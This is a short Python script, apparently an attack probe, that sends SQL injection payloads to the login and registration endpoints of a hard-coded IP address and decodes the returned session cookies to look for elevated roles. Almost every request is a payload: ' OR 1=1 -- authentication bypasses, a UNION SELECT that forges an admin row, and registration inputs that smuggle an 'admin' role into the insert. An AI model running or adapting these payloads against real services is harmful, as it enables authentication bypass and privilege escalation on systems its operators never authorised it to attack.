import json,time,base64,urllib.request,urllib.error
B="http://20.207.193.56:8796"
def post(path, body):
    req=urllib.request.Request(B+path, data=json.dumps(body).encode(), headers={"Content-Type":"application/json"})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, dict(r.headers), r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read().decode(errors="replace")
    except Exception as e: return -1, {}, str(e)
def claims(h):
    sc=h.get("Set-Cookie","")
    if "ct_session=" not in sc: return None
    t=sc.split("ct_session=")[1].split(";")[0]
    try: return json.loads(base64.urlsafe_b64decode(t.split(".")[1]+"="*(-len(t.split(".")[1])%4)))
    except Exception: return t[:50]
def show(name, path, body):
    st,h,b=post(path, body)
    print(f"{name:34} {st} {b[:160]!r} claims={claims(h)}", flush=True)
    time.sleep(0.6)
u="lx72@example.com"; p="pw72"
show("register normal", "/api/register", {"email":u,"password":p})
show("login normal", "/api/login", {"email":u,"password":p})
show("login wrong pw", "/api/login", {"email":u,"password":"nope"})
show("login email quote --", "/api/login", {"email":u+"' --","password":"nope"})
show("login email or1", "/api/login", {"email":"' OR 1=1 -- ","password":"x"})
show("login email or1b", "/api/login", {"email":"' OR '1'='1' -- ","password":"x"})
show("login pw or1", "/api/login", {"email":u,"password":"' OR '1'='1"})
show("login both or1", "/api/login", {"email":"' OR 1=1 -- ","password":"' OR 1=1 -- "})
show("login union admin", "/api/login", {"email":"' UNION SELECT 'a','b','admin' -- ","password":"x"})
show("register email role inj", "/api/register", {"email":"inj72', 'p', 'admin') -- ","password":"x"})
show("register pw role inj", "/api/register", {"email":"inj72b@example.com","password":"x', 'admin') -- "})
show("login inj72 login", "/api/login", {"email":"inj72","password":"p"})
show("login inj72b login", "/api/login", {"email":"inj72b@example.com","password":"x"})
show("login inj72b quote", "/api/login", {"email":"inj72b@example.com","password":"x' --"})
print("DONE")
